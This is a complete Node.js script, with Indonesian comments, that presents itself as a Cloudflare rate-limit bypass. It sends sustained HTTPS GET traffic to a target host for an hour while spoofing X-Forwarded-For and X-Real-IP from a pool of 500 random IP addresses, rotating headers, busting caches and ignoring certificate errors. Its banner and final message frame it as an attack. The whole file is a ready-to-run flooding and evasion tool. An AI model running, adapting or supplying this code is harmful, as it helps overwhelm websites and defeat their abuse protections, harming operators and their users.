// cf_rate_limit_bypass.js
const https = require('https');
const crypto = require('crypto');

class RateLimitBypass {
    constructor(target, ratePerSecond = 30) {
        this.target = target;
        this.ratePerSecond = ratePerSecond;
        this.requests = [];
        this.stats = {
            total: 0,
            success: 0,
            blocked: 0
        };
        
        // Konfigurasi
        this.config = {
            minDelay: 1000 / ratePerSecond, // Delay minimum antar request
            jitterMs: 200,                   // Variasi delay (±200ms)
            maxRetries: 2,                    // Maksimum retry
            timeoutMs: 8000,                   // Timeout request
            ipPoolSize: 500                    // Jumlah IP untuk rotasi
        };
        
        // Pool IP
        this.ipPool = this.generateIPPool(this.config.ipPoolSize);
        
        // Pool headers
        this.headerPool = this.generateHeaders(20);
        
        // Cookie storage
        this.cookies = new Map();
        
        // Queue management
        this.queue = [];
        this.processing = false;
    }
    
    generateIPPool(size) {
        const pool = [];
        const ranges = [
            { start: '1.0.0.0', end: '1.255.255.255' },
            { start: '2.0.0.0', end: '2.255.255.255' },
            { start: '3.0.0.0', end: '3.255.255.255' },
            { start: '8.0.0.0', end: '8.255.255.255' }
        ];
        
        for (let i = 0; i < size; i++) {
            const range = ranges[i % ranges.length];
            const ip = this.randomIPFromRange(range.start, range.end);
            pool.push(ip);
        }
        
        return pool;
    }
    
    randomIPFromRange(start, end) {
        const ipToInt = (ip) => {
            return ip.split('.').reduce((acc, octet) => (acc << 8) + parseInt(octet), 0);
        };
        
        const intToIP = (int) => {
            return [
                (int >>> 24) & 255,
                (int >>> 16) & 255,
                (int >>> 8) & 255,
                int & 255
            ].join('.');
        };
        
        const startInt = ipToInt(start);
        const endInt = ipToInt(end);
        const randomInt = Math.floor(Math.random() * (endInt - startInt)) + startInt;
        
        return intToIP(randomInt);
    }
    
    generateHeaders(count) {
        const headers = [];
        const userAgents = [
            'Mozilla/5.0 (Windows NT 10.0; Win64; x64) AppleWebKit/537.36 Chrome/120.0.0.0 Safari/537.36',
            'Mozilla/5.0 (Macintosh; Intel Mac OS X 10_15_7) AppleWebKit/605.1.15 Safari/605.1.15',
            'Mozilla/5.0 (X11; Linux x86_64) AppleWebKit/537.36 Chrome/120.0.0.0 Safari/537.36'
        ];
        
        for (let i = 0; i < count; i++) {
            headers.push({
                'User-Agent': userAgents[Math.floor(Math.random() * userAgents.length)],
                'Accept': 'text/html,application/xhtml+xml,application/xml;q=0.9,*/*;q=0.8',
                'Accept-Language': 'en-US,en;q=0.5',
                'Accept-Encoding': 'gzip, deflate, br',
                'Cache-Control': 'no-cache',
                'Pragma': 'no-cache',
                'DNT': '1',
                'Upgrade-Insecure-Requests': '1'
            });
        }
        
        return headers;
    }
    
    async makeRequest() {
        return new Promise((resolve, reject) => {
            const ip = this.ipPool[Math.floor(Math.random() * this.ipPool.length)];
            const headers = { ...this.headerPool[Math.floor(Math.random() * this.headerPool.length)] };
            
            // Add IP headers
            headers['X-Forwarded-For'] = ip;
            headers['X-Real-IP'] = ip;
            
            // Add cookie if exists
            if (this.cookies.has(ip)) {
                headers['Cookie'] = this.cookies.get(ip);
            }
            
            // Cache buster
            const cacheBuster = crypto.randomBytes(4).toString('hex');
            
            const options = {
                hostname: this.target,
                port: 443,
                path: `/?_=${cacheBuster}`,
                method: 'GET',
                headers: headers,
                timeout: this.config.timeoutMs,
                rejectUnauthorized: false
            };
            
            const req = https.request(options, (res) => {
                let data = '';
                res.on('data', (chunk) => data += chunk);
                
                res.on('end', () => {
                    this.stats.total++;
                    
                    // Handle response
                    if (res.statusCode === 200 || res.statusCode === 301 || res.statusCode === 302) {
                        this.stats.success++;
                        
                        // Save cookies
                        if (res.headers['set-cookie']) {
                            this.cookies.set(ip, res.headers['set-cookie'].join('; '));
                        }
                        
                        resolve({
                            status: res.statusCode,
                            ip: ip
                        });
                    } else if (res.statusCode === 429 || res.statusCode === 503) {
                        this.stats.blocked++;
                        
                        // Rate limited - wait
                        const retryAfter = parseInt(res.headers['retry-after']) || 60;
                        setTimeout(() => {
                            reject(new Error('Rate limited'));
                        }, retryAfter * 1000);
                    } else {
                        this.stats.blocked++;
                        reject(new Error(`HTTP ${res.statusCode}`));
                    }
                });
            });
            
            req.on('error', (error) => {
                this.stats.blocked++;
                this.stats.total++;
                reject(error);
            });
            
            req.on('timeout', () => {
                req.destroy();
                this.stats.blocked++;
                this.stats.total++;
                reject(new Error('Timeout'));
            });
            
            req.end();
        });
    }
    
    async processQueue() {
        if (this.processing) return;
        this.processing = true;
        
        while (this.queue.length > 0) {
            const resolve = this.queue.shift();
            
            // Rate limiting dengan jitter
            const baseDelay = 1000 / this.ratePerSecond;
            const jitter = (Math.random() - 0.5) * this.config.jitterMs;
            const delay = Math.max(10, baseDelay + jitter);
            
            await new Promise(r => setTimeout(r, delay));
            
            // Execute request with retry
            let success = false;
            for (let retry = 0; retry < this.config.maxRetries && !success; retry++) {
                try {
                    const result = await this.makeRequest();
                    resolve(result);
                    success = true;
                } catch (error) {
                    if (retry === this.config.maxRetries - 1) {
                        resolve({ error: error.message });
                    } else {
                        // Exponential backoff
                        await new Promise(r => setTimeout(r, 1000 * Math.pow(2, retry)));
                    }
                }
            }
        }
        
        this.processing = false;
    }
    
    async request() {
        return new Promise((resolve) => {
            this.queue.push(resolve);
            this.processQueue();
        });
    }
    
    start(durationSeconds = 3600) {
        console.log(`
╔══════════════════════════════════════════════════════╗
║    CLOUDFLARE RATE LIMIT BYPASS (JAVASCRIPT)        ║
║    Target: ${this.target.padEnd(36)} ║
║    Rate: ${this.ratePerSecond} requests/sec                     ║
║    IP Pool: ${this.config.ipPoolSize} addresses                      ║
║    Duration: ${durationSeconds}s                                 ║
╚══════════════════════════════════════════════════════╝
        `);
        
        const startTime = Date.now();
        const endTime = startTime + (durationSeconds * 1000);
        
        // Stats reporter
        const statsInterval = setInterval(() => {
            const elapsed = (Date.now() - startTime) / 1000;
            const successRate = this.stats.total > 0 
                ? (this.stats.success / this.stats.total * 100).toFixed(1)
                : '0.0';
            
            console.log(`\r[+] RPS: ${(this.stats.total / elapsed).toFixed(1)} | Success: ${this.stats.success} (${successRate}%) | Blocked: ${this.stats.blocked} | Total: ${this.stats.total}`);
        }, 5000);
        
        // Continuous requests
        const runLoop = async () => {
            while (Date.now() < endTime) {
                await this.request();
            }
            
            clearInterval(statsInterval);
            console.log('\n[+] Attack completed');
        };
        
        runLoop();
    }
}

// Usage
const bypass = new RateLimitBypass('example.com', 30); // 30 req/sec
bypass.start(3600); // Jalan 1 jam